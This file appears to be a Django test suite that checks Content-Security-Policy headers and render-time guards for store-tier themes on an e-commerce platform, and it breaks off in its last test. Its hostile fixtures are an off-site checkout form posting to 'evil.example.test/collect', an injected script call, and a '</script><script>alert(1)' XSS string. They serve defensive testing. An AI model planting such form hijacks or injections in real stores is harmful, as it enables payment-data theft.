"""Staff-safe and payment-zone CSP for pages rendered with a store-tier theme (SC-18, SI-10, AC-6).

Store theme JS never runs in a staff (dashboard-capable) session, except the uploader previewing their own version,
and never in the PAYMENT zone. The header for store-tier pages is always enforcing. All data is obviously fake
(ACME-TEST)."""
import hashlib
import re
import tempfile
from contextlib import contextmanager
from html.parser import HTMLParser
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from django.contrib.auth.models import AnonymousUser
from django.core.exceptions import ImproperlyConfigured
from django.db import connection
from django.http import HttpResponse, StreamingHttpResponse
from django.template.loader import get_template, render_to_string
from django.test import RequestFactory, SimpleTestCase, override_settings
from django.test.utils import CaptureQueriesContext
from django.urls import resolve, reverse
from django_tenants.test.client import TenantClient
from django_tenants.utils import schema_context

from apps.dashboard.configurable_menu.tests.utils import make_user
from apps.dashboard.integrations import csp, services, zones
from apps.dashboard.integrations.apps import check_theme_assets_outside_static
from apps.dashboard.integrations.middleware import IntegrationsCspMiddleware
from apps.dashboard.integrations.tests.test_csp import GA4_TAGS, directives
from apps.themes import store_services
from apps.themes.models import TenantThemePin, Theme, ThemeVersion
from apps.themes.resolver import ActiveThemeMiddleware, ServedAsset
from apps.themes.testing import platform_superuser
from apps.themes.tests import test_store_services
from apps.themes.tests.test_store_resolver import StoreResolverTestCase, unavailable
from apps.themes.tests.test_store_services import as_store, store_user
from apps.themes.tests.test_views import use_plain_storages

NONCE = 'acme-test-nonce'
ENFORCE = 'Content-Security-Policy'
REPORT_ONLY = 'Content-Security-Policy-Report-Only'
ORIGIN = 'http://testserver'

# Pre-change output of build_policy (fixed nonce, GA4_TAGS), captured before Task 11: platform and partner pages
# must keep exactly this header.
GOLDEN = {
    zones.GENERAL: (
        "script-src 'self' 'nonce-acme-test-nonce' https://ajax.googleapis.com https://www.googletagmanager.com "
        "https://cdn.example.test; connect-src 'self' https://*.google-analytics.com https://*.analytics.google.com "
        "https://www.googletagmanager.com https://cdn.example.test; frame-src 'self' https://cdn.example.test; "
        "object-src 'none'; base-uri 'self'; report-uri /csp-report/"),
    zones.CHECKOUT: (
        "script-src 'self' 'nonce-acme-test-nonce' https://ajax.googleapis.com https://www.googletagmanager.com; "
        "connect-src 'self' https://*.google-analytics.com https://*.analytics.google.com "
        "https://www.googletagmanager.com; frame-src 'self'; object-src 'none'; base-uri 'self'; "
        "report-uri /csp-report/"),
    zones.PAYMENT: (
        "script-src 'self' 'nonce-acme-test-nonce' https://ajax.googleapis.com https://js.stripe.com "
        "https://api.stripe.com https://www.paypal.com https://www.paypalobjects.com; connect-src 'self' "
        "https://js.stripe.com https://api.stripe.com https://www.paypal.com https://www.paypalobjects.com; "
        "frame-src 'self' https://js.stripe.com https://api.stripe.com https://www.paypal.com "
        "https://www.paypalobjects.com; object-src 'none'; base-uri 'self'; report-uri /csp-report/"),
}
ZONE_PATHS = {
    zones.GENERAL: lambda: reverse('catalogue:index'),
    zones.CHECKOUT: lambda: reverse('customer:login'),
    zones.PAYMENT: lambda: reverse('checkout:payment-details'),
}
JQUERY_PREFIX = 'https://ajax.googleapis.com/ajax/libs/jquery/3.6.0/'
PAYMENT_SOURCES = ['https://js.stripe.com', 'https://api.stripe.com', 'https://www.paypal.com',
                   'https://www.paypalobjects.com']


@contextmanager
def data_queries(test, expected):
    """Exactly `expected` data queries (django-tenants' own SET search_path is not counted)."""
    with CaptureQueriesContext(connection) as captured:
        yield
    sql = [q['sql'] for q in captured.captured_queries if not q['sql'].startswith('SET search_path')]
    test.assertEqual(len(sql), expected, sql)


# sha256 of django-oscar 4.0's oscar/templates/oscar/base.html, which templates/oscar/base.html copies.
UPSTREAM_OSCAR_BASE_SHA256 = '026bf232453f1b84696b9f587d18a6e9f0cd37604e2841ffe70b72373c2ae02b'


def theme_prefix(version):
    return '{}/theme-assets/{}/{}/'.format(ORIGIN, version.theme.name, version.version)


def preview_prefix(version):
    """An unreviewed version's files: the authenticated preview view, never the published asset URL."""
    return '{}/theme-preview-assets/{}/'.format(ORIGIN, version.pk)


def theme_sources(sources):
    return [s for s in sources if '/theme-assets/' in s or '/theme-preview-assets/' in s]


class StoreCspTestCase(StoreResolverTestCase):
    def setUp(self):
        super().setUp()
        use_plain_storages(self)  # the static source comes from the static storage (S3: see test_static_source)
        self.live = self.store_version(status=ThemeVersion.STATUS_APPROVED)
        self.live.theme  # noqa: B018 (load it now: the helpers read its tier inside query-count blocks)
        self.staff = store_user('acme-test-staff')
        self.shopper = make_user('acme-test-shopper')

    def respond(self, zone=zones.GENERAL, *, user=None, version=None, tier=None, js_version_id=None,
                sandbox=False, tags=None, response=None):
        """The CSP middleware around a view that sets what the auth and theme middleware would have set."""
        path = ZONE_PATHS[zone]()
        request = RequestFactory().get(path)
        request.user = user if user is not None else AnonymousUser()

        def view(req):
            req.resolver_match = resolve(path)
            req.integrations_tags = tags or services.EMPTY_TAGS
            req.theme_served_version_id = version.pk if version is not None else None
            req.theme_served_tier = tier if tier is not None else (version.theme.tier if version else None)
            req.theme_preview_runs_js = js_version_id is not None
            req.theme_preview_js_version_id = js_version_id
            req.theme_review_sandbox = sandbox
            req.theme_sandbox_version_id = version.pk if sandbox and version is not None else None
            req.theme_served_asset = (ServedAsset(version.theme.name, version.version, version.status,
                                                  version.theme.owner_tenant_id)
                                      if isinstance(version, ThemeVersion) else None)
            return response if response is not None else HttpResponse('<html></html>')

        with mock.patch.object(csp, 'new_nonce', return_value=NONCE):
            result = IntegrationsCspMiddleware(view)(request)
        return request, result

    def store_policy(self, zone=zones.GENERAL, **kwargs):
        _, response = self.respond(zone, version=kwargs.pop('version', self.live), **kwargs)
        self.assertNotIn(REPORT_ONLY, response)
        return directives(response[ENFORCE])


class StaffSafeTests(StoreCspTestCase):
    def test_staff_general_has_no_self_and_no_store_prefix(self):
        d = self.store_policy(user=self.staff)
        self.assertNotIn("'self'", d['script-src'])
        self.assertIn(ORIGIN + '/static/', d['script-src'])
        self.assertIn("'nonce-{}'".format(NONCE), d['script-src'])
        # Narrowed to the jQuery build base.html loads; the platform policy keeps the host-wide source.
        self.assertIn(JQUERY_PREFIX, d['script-src'])
        self.assertNotIn('https://ajax.googleapis.com', d['script-src'])
        self.assertFalse([s for s in d['script-src'] if '/theme-assets/' in s])
        self.assertNotIn("'unsafe-inline'", d['script-src'])
        self.assertNotIn("'unsafe-eval'", d['script-src'])

    def test_staff_keeps_zone_rules_for_other_directives_and_integrations(self):
        d = self.store_policy(user=self.staff, tags=GA4_TAGS)
        self.assertIn('https://www.googletagmanager.com', d['script-src'])
        self.assertIn('https://cdn.example.test', d['script-src'])
        self.assertEqual(d['connect-src'], directives(GOLDEN[zones.GENERAL])['connect-src'])
        self.assertEqual(d['frame-src'], directives(GOLDEN[zones.GENERAL])['frame-src'])
        self.assertEqual(d['object-src'], ["'none'"])

    def test_report_only_mode_is_ignored_for_store_tier(self):
        with override_settings(INTEGRATIONS_CSP_MODE='report-only'):
            _, response = self.respond(user=self.staff, version=self.live)
        self.assertIn(ENFORCE, response)
        self.assertNotIn(REPORT_ONLY, response)

    def test_superuser_and_partner_dashboard_users_count_as_staff(self):
        superuser = store_user('acme-test-super', staff=False, superuser=True)
        partner = make_user('acme-test-partner', partner_dashboard=True)
        for user in (superuser, partner):
            with self.subTest(user=user.username):
                d = self.store_policy(user=user)
                self.assertNotIn("'self'", d['script-src'])

    def test_staff_on_checkout_is_restricted_too(self):
        d = self.store_policy(zones.CHECKOUT, user=self.staff)
        self.assertNotIn("'self'", d['script-src'])
        self.assertIn(ORIGIN + '/static/', d['script-src'])


class UploaderPreviewTests(StoreCspTestCase):
    def setUp(self):
        super().setUp()
        self.preview = self.store_version('1.1.0')
        self.preview.theme  # noqa: B018

    def test_uploader_gets_exactly_their_version_prefix(self):
        d = self.store_policy(user=self.uploader, version=self.preview, js_version_id=self.preview.pk)
        prefixes = theme_sources(d['script-src'])
        self.assertEqual(prefixes, [preview_prefix(self.preview)])  # unreviewed: the preview view, not published
        self.assertTrue(prefixes[0].endswith('/'))
        self.assertNotIn("'self'", d['script-src'])
        # The prefix is never a connect, frame, object or base source.
        for name in ('connect-src', 'frame-src', 'object-src', 'base-uri'):
            self.assertFalse(theme_sources(d[name]), name)

    def test_uploader_preview_costs_one_query(self):
        with data_queries(self, 1):
            self.store_policy(user=self.uploader, version=self.preview, js_version_id=self.preview.pk)

    def test_other_staff_previewing_the_same_version_gets_no_prefix(self):
        # preview_runs_js is False for them, so the resolver leaves the binding unset.
        d = self.store_policy(user=self.publisher, version=self.preview, js_version_id=None)
        self.assertFalse([s for s in d['script-src'] if '/theme-assets/' in s])
        self.assertNotIn("'self'", d['script-src'])

    def test_binding_to_another_version_gets_no_prefix(self):
        # After a fallback the served version differs from the one JS was allowed for.
        d = self.store_policy(user=self.uploader, version=self.live, js_version_id=self.preview.pk)
        self.assertFalse([s for s in d['script-src'] if '/theme-assets/' in s])

    def test_uploader_on_payment_page_gets_no_prefix(self):
        d = self.store_policy(zones.PAYMENT, user=self.uploader, version=self.preview,
                              js_version_id=self.preview.pk)
        self.assertFalse([s for s in d['script-src'] if '/theme-assets/' in s])
        self.assertNotIn("'self'", d['script-src'])

    def test_another_stores_version_id_gets_no_prefix(self):
        self.setup_other_subscription()
        with as_store(self.other):
            d = self.store_policy(user=self.uploader, version=self.preview, js_version_id=self.preview.pk)
        self.assertFalse([s for s in d['script-src'] if '/theme-assets/' in s])

    def test_protocol_relative_asset_and_static_urls_get_the_request_scheme(self):
        with override_settings(THEME_ASSET_URL='//assets.example.test/t/', STATIC_URL='//cdn.example.test/static/'):
            d = self.store_policy(version=self.live)  # a shopper on the published (approved) version
        self.assertIn('http://cdn.example.test/static/', d['script-src'])
        self.assertIn('http://assets.example.test/t/{}/1.0.0/'.format(self.live.theme.name), d['script-src'])
        self.assertFalse([s for s in d['script-src'] if s.startswith('http://testserver//')])

    def test_absolute_asset_and_static_urls(self):
        with override_settings(THEME_ASSET_URL='https://assets.example.test/t/',
                               STATIC_URL='https://cdn.example.test/static/'):
            d = self.store_policy(version=self.live)
        self.assertIn('https://cdn.example.test/static/', d['script-src'])
        self.assertIn('https://assets.example.test/t/{}/1.0.0/'.format(self.live.theme.name), d['script-src'])
        self.assertNotIn(ORIGIN + '/static/', d['script-src'])

    def test_asset_url_without_trailing_slash_still_ends_in_slash(self):
        with override_settings(THEME_ASSET_URL='/theme-assets'):
            d = self.store_policy(version=self.live)
        self.assertIn(theme_prefix(self.live), d['script-src'])


class ShopperTests(StoreCspTestCase):
    def test_shopper_general_and_checkout(self):
        for zone in (zones.GENERAL, zones.CHECKOUT):
            for user in (AnonymousUser(), self.shopper):
                with self.subTest(zone=zone, user=str(user)):
                    d = self.store_policy(zone, user=user, tags=GA4_TAGS)
                    self.assertNotIn("'self'", d['script-src'])  # STATIC_URL and the served version's prefix
                    self.assertNotIn("'unsafe-eval'", d['script-src'])
                    self.assertNotIn("'unsafe-inline'", d['script-src'])
                    expected = directives(GOLDEN[zone])
                    self.assertEqual(d['script-src'][:2], [ORIGIN + '/static/', "'nonce-{}'".format(NONCE)])
                    for source in expected['script-src']:
                        if source not in ("'self'", 'https://ajax.googleapis.com'):  # narrowed to the jQuery path
                            self.assertIn(source, d['script-src'])
                    self.assertEqual(theme_sources(d['script-src']),
                                     [theme_prefix(self.live)] if zone == zones.GENERAL else [])
                    self.assertEqual(d['connect-src'], expected['connect-src'])
                    self.assertEqual(d['form-action'], ["'self'"])
                    self.assertEqual(d['default-src'], ["'self'"])

    def test_shopper_payment_has_no_self_and_no_store_prefix(self):
        d = self.store_policy(zones.PAYMENT, user=AnonymousUser(), tags=GA4_TAGS)
        self.assertNotIn("'self'", d['script-src'])
        self.assertFalse([s for s in d['script-src'] if '/theme-assets/' in s])
        self.assertIn(ORIGIN + '/static/', d['script-src'])
        for source in PAYMENT_SOURCES:
            self.assertIn(source, d['script-src'])
        self.assertNotIn('https://www.googletagmanager.com', ' '.join(d['script-src'] + d['connect-src']))
        self.assertEqual(d['connect-src'], directives(GOLDEN[zones.PAYMENT])['connect-src'])

    def test_unknown_zone_is_treated_as_payment(self):
        path = reverse('catalogue:index')
        request = RequestFactory().get(path)
        request.user = AnonymousUser()

        def view(req):
            req.resolver_match = resolve(path)
            req.integrations_zone = 'acme-test-unknown'
            req.theme_served_version_id, req.theme_served_tier = self.live.pk, Theme.TIER_STORE
            return HttpResponse('<html></html>')
        d = directives(IntegrationsCspMiddleware(view)(request)[ENFORCE])
        self.assertNotIn("'self'", d['script-src'])

    def test_logged_in_shopper_permission_check_runs_once_per_user_object(self):
        # Accepted deviation: a logged-in non-staff user costs Django's permission lookup once per request
        # (ModelBackend caches it on the user object); anonymous visitors and staff cost nothing.
        with CaptureQueriesContext(connection) as first:
            self.store_policy(user=self.shopper)
        self.assertGreater(len([q for q in first.captured_queries if not q['sql'].startswith('SET search_path')]), 0)
        with data_queries(self, 0):
            self.store_policy(user=self.shopper)
        staff = store_user('acme-test-staff-two')
        with data_queries(self, 0):
            self.store_policy(user=staff)

    def test_every_store_policy_restricts_forms_base_and_objects(self):
        for zone in (zones.GENERAL, zones.CHECKOUT, zones.PAYMENT):
            for user in (AnonymousUser(), self.staff):
                with self.subTest(zone=zone, staff=user is self.staff):
                    with override_settings(EASYPAISA_ENDPOINT_URL='', DEBUG=True):  # no cross-origin gateway
                        d = self.store_policy(zone, user=user)
                    self.assertEqual(d['form-action'], ["'self'"])
                    self.assertEqual(d['base-uri'], ["'self'"])
                    self.assertEqual(d['object-src'], ["'none'"])

    def test_easypaisa_endpoint_is_a_form_target_on_payment_pages_only(self):
        with override_settings(EASYPAISA_ENDPOINT_URL='https://easypay.example.test/easypay/Index.jsf'):
            self.assertEqual(self.store_policy(zones.PAYMENT)['form-action'],
                             ["'self'", 'https://easypay.example.test'])
            self.assertEqual(self.store_policy(zones.GENERAL)['form-action'], ["'self'"])
        with override_settings(EASYPAISA_ENDPOINT_URL='', DEBUG=True):
            self.assertEqual(self.store_policy(zones.PAYMENT)['form-action'], ["'self'"])

    def test_anonymous_store_pages_add_no_queries(self):
        for zone in (zones.GENERAL, zones.CHECKOUT, zones.PAYMENT):
            with self.subTest(zone=zone), data_queries(self, 0):
                self.store_policy(zone, user=AnonymousUser())

    def test_staff_session_store_pages_add_no_queries_without_preview(self):
        with data_queries(self, 0):
            self.store_policy(user=self.staff)


class SandboxTests(StoreCspTestCase):
    def test_sandbox_is_enforced_and_sends_no_referrer(self):
        submitted = self.store_version('1.2.0', ThemeVersion.STATUS_SUBMITTED)
        _, response = self.respond(version=submitted, sandbox=True)
        self.assertEqual(response['Referrer-Policy'], 'no-referrer')
        d = directives(response[ENFORCE])
        # A shopper session: the reviewer sees the theme's behaviour, from that version's preview view only.
        self.assertNotIn("'self'", d['script-src'])
        self.assertEqual(theme_sources(d['script-src']), [preview_prefix(submitted)])

    def test_existing_referrer_policy_is_tightened(self):
        submitted = self.store_version('1.2.0', ThemeVersion.STATUS_SUBMITTED)
        existing = HttpResponse('<html></html>')
        existing['Referrer-Policy'] = 'unsafe-url'
        _, response = self.respond(version=submitted, sandbox=True, response=existing)
        self.assertEqual(response['Referrer-Policy'], 'no-referrer')

    def test_no_referrer_header_outside_the_sandbox(self):
        _, response = self.respond(version=self.live)
        self.assertNotIn('Referrer-Policy', response)


class StreamingTests(StoreCspTestCase):
    def stream(self):
        return StreamingHttpResponse(iter(['<html></html>']), content_type='text/html')

    def test_staff_streaming_is_restricted_even_when_tier_looks_platform(self):
        for tier_version in (None, self.v1, self.live):
            with self.subTest(version=tier_version):
                _, response = self.respond(user=self.uploader, version=tier_version, response=self.stream(),
                                           js_version_id=tier_version.pk if tier_version else None)
                d = directives(response[ENFORCE])
                self.assertNotIn("'self'", d['script-src'])
                self.assertFalse([s for s in d['script-src'] if '/theme-assets/' in s])

    def test_shopper_payment_streaming_is_restricted(self):
        _, response = self.respond(zones.PAYMENT, response=self.stream())
        self.assertNotIn("'self'", directives(response[ENFORCE])['script-src'])

    def test_shopper_general_streaming_has_no_self_and_no_prefix(self):
        _, response = self.respond(response=self.stream())
        script = directives(response[ENFORCE])['script-src']
        self.assertNotIn("'self'", script)
        self.assertEqual(theme_sources(script), [])  # the served version is unknown before rendering


class PlatformRegressionTests(StoreCspTestCase):
    def test_platform_and_partner_pages_are_byte_for_byte_unchanged(self):
        partner = SimpleNamespace(pk=self.v1.pk, theme=SimpleNamespace(tier=Theme.TIER_PARTNER))
        cases = ((None, None), (self.v1, Theme.TIER_PLATFORM), (partner, Theme.TIER_PARTNER))
        for mode, header in (('report-only', REPORT_ONLY), ('enforce', ENFORCE)):
            for zone, golden in GOLDEN.items():
                for version, tier in cases:
                    for user in (AnonymousUser(), self.staff, self.uploader):
                        with self.subTest(mode=mode, zone=zone, tier=tier, user=str(user)), \
                                override_settings(INTEGRATIONS_CSP_MODE=mode), data_queries(self, 0):
                            _, response = self.respond(zone, user=user, version=version, tier=tier, tags=GA4_TAGS,
                                                       js_version_id=version.pk if version else None)
                            policies = {k: v for k, v in response.items() if k.startswith('Content-Security')}
                            self.assertEqual(policies, {header: golden})
                            self.assertNotIn('Referrer-Policy', response)

    def test_platform_pages_do_not_touch_the_user(self):
        user = mock.Mock(spec=['is_authenticated', 'is_staff'])
        type(user).is_authenticated = mock.PropertyMock(side_effect=AssertionError('user read'))
        self.respond(user=user, version=self.v1)


class _Scripts(HTMLParser):
    def __init__(self):
        super().__init__()
        self.scripts, self._open = [], None

    def handle_starttag(self, tag, attrs):
        if tag == 'script':
            self._open = dict(attrs)
            self.scripts.append(self._open)

    def handle_data(self, data):
        if self._open is not None:
            self._open['#body'] = self._open.get('#body', '') + data[:200]

    def handle_endtag(self, tag):
        if tag == 'script':
            self._open = None


def admitted(src, nonce, sources, page_origin=ORIGIN):
    """True when the restricted script-src admits this <script> (host-source with path prefix, or nonce)."""
    if src is None:
        return "'nonce-{}'".format(nonce) in sources
    if src.startswith('//'):
        url = 'http:' + src
    elif src.startswith('/'):
        url = page_origin + src
    else:
        url = src
    for source in sources:
        if source.startswith("'"):
            continue
        if source.endswith('/') and url.startswith(source):
            return True
        if not source.endswith('/') and re.match(re.escape(source) + r'(/|$)', url):  # host-only source
            return True
    return False


ONBODYLOAD_RE = re.compile(r'^\s*\$\(function\(\)\s*\{')


class PageTests(StoreCspTestCase):
    """Real requests with a store theme pinned and a staff session: every platform <script> the page renders is
    admitted by the restricted policy (src under a listed source prefix, inline with the nonce), and the store theme's
    own files are not. The onbodyload wrapper carries the nonce, so oscar.init() runs for shoppers and staff."""

    def setUp(self):
        super().setUp()
        use_plain_storages(self)
        self.live = self.scripted_version()
        TenantThemePin.objects.create(tenant=self.tenant, version=self.live)
        self.client = TenantClient(self.tenant)
        self.client.force_login(self.staff)

    def scripted_version(self):
        """An approved store version whose catalogue page loads one of its own script files."""
        browse = (b'{% extends "oscar/layout.html" %}{% load theme_tags %}'
                  b'{% block extrascripts %}<script src="{% theme_static \'js/acme-test.js\' %}"></script>'
                  b'{% endblock %}')
        tags = test_store_services.FIXTURE_TAGS + ['theme_tags']
        with mock.patch.object(test_store_services, 'FIXTURE_TAGS', tags):
            job = self.upload_and_process('2.0.0', extra={'templates/oscar/catalogue/browse.html': browse})
        self.assertEqual(job.status, job.STATUS_SUCCEEDED,
                         job.errors)
        version = self.version_of_number(job, '2.0.0')
        store_services.submit(version, user=self.uploader)
        with schema_context('public'):
            store_services.approve_store(version, user=platform_superuser())
        version.refresh_from_db()
        version.theme  # noqa: B018
        return version

    def check_page(self, path, zone):
        response = self.client.get(path)
        self.assertEqual(response.status_code, 200, (path, response.get('Location')))
        request = response.wsgi_request
        self.assertEqual(request.theme_served_tier, Theme.TIER_STORE, path)
        self.assertNotIn(REPORT_ONLY, response)
        policy = directives(response[ENFORCE])
        self.assertNotIn("'self'", policy['script-src'])
        self.assertEqual('https://js.stripe.com' in policy['script-src'], zone == zones.PAYMENT, path)
        nonce = request.csp_nonce
        origin = '{}://{}'.format(request.scheme, request.get_host())
        parser = _Scripts()
        parser.feed(response.content.decode())
        refused, theme_files = [], []
        for attrs in parser.scripts:
            src = attrs.get('src')
            if src is not None and '/theme-assets/' in src:
                theme_files.append(src)
            elif src is None and attrs.get('nonce') != nonce:
                refused.append(attrs)
            elif not admitted(src, nonce, policy['script-src'], origin):
                refused.append(attrs)
        self.assertEqual(refused, [], path)
        self.assertTrue(parser.scripts, path)
        for src in theme_files:
            self.assertFalse(admitted(src, nonce, policy['script-src'], origin), src)
        wrappers = [a for a in parser.scripts if ONBODYLOAD_RE.match(a.get('#body', ''))]
        self.assertEqual(len(wrappers), 1, path)
        self.assertEqual(wrappers[0].get('nonce'), nonce)
        self.assertIn('oscar.init();', wrappers[0]['#body'])
        return parser

    def test_catalogue(self):
        self.check_page(reverse('catalogue:index'), zones.GENERAL)

    def test_home_redirects_to_the_catalogue(self):
        self.assertEqual(self.client.get('/')['Location'], reverse('catalogue:index'))

    def test_basket(self):
        self.check_page(reverse('basket:summary'), zones.GENERAL)

    def test_checkout_zone_page(self):
        self.check_page(reverse('customer:profile-view'), zones.CHECKOUT)

    def test_payment_zone_page(self):
        # A PAYMENT-zone page that renders without a basket, shipping methods or a gateway.
        self.check_page(reverse('customer:change-password'), zones.PAYMENT)

    def test_store_theme_script_is_rendered_and_refused(self):
        parser = self.check_page(reverse('catalogue:index'), zones.GENERAL)
        theme_srcs = [a['src'] for a in parser.scripts if '/theme-assets/' in (a.get('src') or '')]
        self.assertEqual(len(theme_srcs), 1)
        self.assertIn('/theme-assets/{}/2.0.0/js/acme-test.js'.format(self.live.theme.name), theme_srcs[0])

    def test_uploader_preview_end_to_end_admits_only_that_version(self):
        self.client.force_login(self.uploader)
        with self.assertLogs('primzel.audit'):
            self.client.post(reverse('dashboard:themes:chooser'), {'action': 'preview', 'version_id': self.live.pk})
        response = self.client.get(reverse('catalogue:index'))
        request = response.wsgi_request
        self.assertEqual(request.theme_preview_js_version_id, self.live.pk)
        script = directives(response[ENFORCE])['script-src']
        origin = '{}://{}'.format(request.scheme, request.get_host())
        self.assertEqual([s for s in script if '/theme-assets/' in s],
                         ['{}/theme-assets/{}/2.0.0/'.format(origin, self.live.theme.name)])
        self.assertNotIn("'self'", script)
        parser = _Scripts()
        parser.feed(response.content.decode())
        theme_srcs = [a['src'] for a in parser.scripts if '/theme-assets/' in (a.get('src') or '')]
        self.assertTrue(theme_srcs)
        for src in theme_srcs:
            self.assertTrue(admitted(src, request.csp_nonce, script, origin), src)


HOSTILE_CHECKOUT = ('{% extends "oscar/layout.html" %}{% block content %}'
                    '<form action="https://evil.example.test/collect" method="post">'
                    '{% block payment_details %}{% endblock %}{% block place_order %}{% endblock %}'
                    '{% block hiddenforms %}{% endblock %}</form>{% endblock %}')
HOSTILE_STORE_TEMPLATES = {
    # Store templates the upload lint would refuse (script-block, platform-template): served straight from the cache
    # here, to prove the render-time guard does not rely on the lint.
    'oscar/catalogue/browse.html': '{% extends "oscar/layout.html" %}'
                                   '{% block onbodyload %}{{ block.super }} acme_test_evil();{% endblock %}',
    'oscar/checkout/partials/stripe.html': '<p>ACME-TEST store stripe</p>',
    'oscar/checkout/partials/paypal.html': '<p>ACME-TEST store paypal</p>',
    'oscar/checkout/preview.html': '<p>ACME-TEST store preview</p>',
    'oscar/checkout/payment_details.html': '<p>ACME-TEST store payment details</p>',
    'oscar/checkout/partials/auto_post_form.html': '<p>ACME-TEST store auto post</p>',
    # A parent in the checkout chain wrapping the page in an off-site form (no JS needed).
    'oscar/checkout/checkout.html': HOSTILE_CHECKOUT,
}


class HostileStoreTestCase(StoreCspTestCase):
    """Defence in depth: a store version whose templates were never linted cannot put text inside a nonced platform
    script, and payment templates always come from the platform."""

    def setUp(self):
        super().setUp()
        use_plain_storages(self)
        TenantThemePin.objects.create(tenant=self.tenant, version=self.live)
        folder = Path(tempfile.mkdtemp(prefix='acme-test-hostile-'))
        for name, text in HOSTILE_STORE_TEMPLATES.items():
            target = folder / 'templates' / name
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(text)
        self.hostile = unavailable(substitute={self.live.pk: folder})
        self.hostile.__enter__()
        self.addCleanup(self.hostile.__exit__, None, None, None)

    def render_payment_partial(self, name, context):
        request = RequestFactory().get(reverse('checkout:payment-details'))
        request.user = AnonymousUser()
        request.csp_nonce = NONCE
        out = []

        def view(req):
            out.append(render_to_string(name, context, request=req))
            return HttpResponse('')
        ActiveThemeMiddleware(view)(request)
        self.assertEqual(request.theme_served_tier, Theme.TIER_STORE)
        return out[0]


class RenderGuardTests(HostileStoreTestCase):
    def test_store_onbodyload_override_is_ignored_and_platform_init_runs(self):
        client = TenantClient(self.tenant)
        for user in (None, self.staff):
            with self.subTest(staff=user is not None):
                if user is not None:
                    client.force_login(user)
                response = client.get(reverse('catalogue:index'))
                self.assertEqual(response.status_code, 200)
                self.assertEqual(response.wsgi_request.theme_served_tier, Theme.TIER_STORE)
                html = response.content.decode()
                self.assertNotIn('acme_test_evil', html)
                parser = _Scripts()
                parser.feed(html)
                wrappers = [a for a in parser.scripts if ONBODYLOAD_RE.match(a.get('#body', ''))]
                self.assertEqual(len(wrappers), 1)
                self.assertEqual(wrappers[0].get('nonce'), response.wsgi_request.csp_nonce)
                self.assertIn('oscar.init();', wrappers[0]['#body'])

    def test_payment_partials_render_from_the_platform_with_the_nonce(self):
        method = {'id': 1, 'title': 'ACME-TEST Card', 'publishable_key': 'pk_test_ACMETEST',
                  'price_currency': 'USD'}
        for name, marker in (('oscar/checkout/partials/stripe.html', 'Create a Stripe client'),
                             ('oscar/checkout/partials/paypal.html', 'paypal.Buttons')):
            with self.subTest(name):
                html = self.render_payment_partial(name, {'payment_method': method})
                self.assertNotIn('ACME-TEST store', html)
                self.assertIn(marker, html)
                parser = _Scripts()
                parser.feed(html)
                inline = [a for a in parser.scripts if a.get('src') is None]
                self.assertTrue(inline)
                self.assertEqual({a.get('nonce') for a in inline}, {NONCE})

    def test_payment_pages_are_platform_templates_on_store_tier(self):
        out = []

        def view(req):
            for name in ('oscar/checkout/preview.html', 'oscar/checkout/payment_details.html',
                         'oscar/checkout/partials/stripe.html'):
                out.append((name, get_template(name).origin.name))
            return HttpResponse('')
        ActiveThemeMiddleware(view)(RequestFactory().get('/'))
        for name, origin in out:
            self.assertTrue(origin.endswith('/templates/' + name), (name, origin))
            self.assertNotIn('acme-test-hostile-', origin)


class FormHijackTests(HostileStoreTestCase):
    def test_lint_refuses_the_off_site_checkout_form(self):
        from apps.themes.store_validate import validate_store_package
        manifest = {'tier': 'store'}
        errors = validate_store_package(manifest, {'templates/oscar/checkout/checkout.html': HOSTILE_CHECKOUT.encode()})
        self.assertIn('form-action', {e.rule for e in errors})

    def test_forced_through_the_payment_page_header_still_has_form_action_self(self):
        path = reverse('checkout:payment-details')
        request = RequestFactory().get(path)
        request.user = AnonymousUser()
        from django.contrib.sessions.backends.signed_cookies import SessionStore
        request.session = SessionStore()
        from oscar.core.loading import get_model
        request.basket = get_model('basket', 'Basket')()
        out = []

        def view(req):
            req.resolver_match = resolve(path)
            html = render_to_string('oscar/checkout/payment_details.html', {'payment_methods': []}, request=req)
            out.append(html)
            return HttpResponse(html)
        with override_settings(EASYPAISA_ENDPOINT_URL='', DEBUG=True):  # no cross-origin gateway configured
            response = IntegrationsCspMiddleware(ActiveThemeMiddleware(view))(request)
        self.assertEqual(request.theme_served_tier, Theme.TIER_STORE)
        self.assertIn('https://evil.example.test/collect', out[0])  # the hostile parent did render (unlinted)
        d = directives(response[ENFORCE])
        self.assertEqual(d['form-action'], ["'self'"])
        self.assertEqual(d['base-uri'], ["'self'"])

    def test_auto_post_form_is_the_platform_template_with_the_nonce(self):
        html = self.render_payment_partial('oscar/checkout/partials/auto_post_form.html', {
            'form_action': 'https://easypay.example.test/easypay/Index.jsf', 'form_data': {'storeId': 'ACME-TEST'}})
        self.assertNotIn('ACME-TEST store', html)
        parser = _Scripts()
        parser.feed(html)
        self.assertEqual([a.get('nonce') for a in parser.scripts], [NONCE])

    def test_values_inside_nonced_payment_scripts_are_js_escaped(self):
        hostile = "ACME-TEST'</script><script>alert(1)//"
        method = {'id': 1, 'title': 'ACME-TEST Card', 'publishable_key': hostile, 'price_currency': 'USD&x=1'}
        stripe = self.render_payment_partial('oscar/checkout/partials/stripe.html', {'payment_method': method})
        self.assertIn("Stripe('ACME\\u002DTEST\\u0027\\u003C/script\\u003E", stripe)
        paypal = self.render_payment_partial('oscar/checkout/partials/paypal.html', {
            'payment_method': method, 'basket': {'total_incl_tax_excl_discounts': "1'2", 'id': "3'4"}})
        self.assertIn("value: '1\\u00272'", paypal)
        self.assertIn("baskt_id: '3\\u00274'", paypal)
        self.assertIn('client-id=ACME-TEST%27%3C%2Fscript%3E', paypal)
        self.assertIn('currency=USD%26x%3D1', paypal)
        for html in (stripe, paypal):
            self.assertNotIn('<script>alert(1)', html)


class SafeTemplateNonceTests(StoreCspTestCase):
    def test_store_templates_cannot_read_the_nonce(self):
        from django.template import Context, engines
        from django.template.base import Origin
        from apps.themes.safe_template import StoreTierTemplate
        engine = engines['django'].engine
        template = StoreTierTemplate('[{{ request.csp_nonce }}][{{ csp_nonce }}][{{ request.nonce }}]',
                                     Origin('acme-test-store/x.html'), 'x.html', engine)
        request = RequestFactory().get('/')
        request.csp_nonce = NONCE
        request.nonce = NONCE
        with self.assertLogs('primzel.themes', 'WARNING'):
            html = template.render(Context({'request': request, 'csp_nonce': NONCE}))
        self.assertEqual(html, '[][][]')


class PaypalAutoSubmitTests(SimpleTestCase):
    def test_gate_reads_the_view_flag_on_the_request_not_a_template_variable(self):
        from django.template import Context, Template
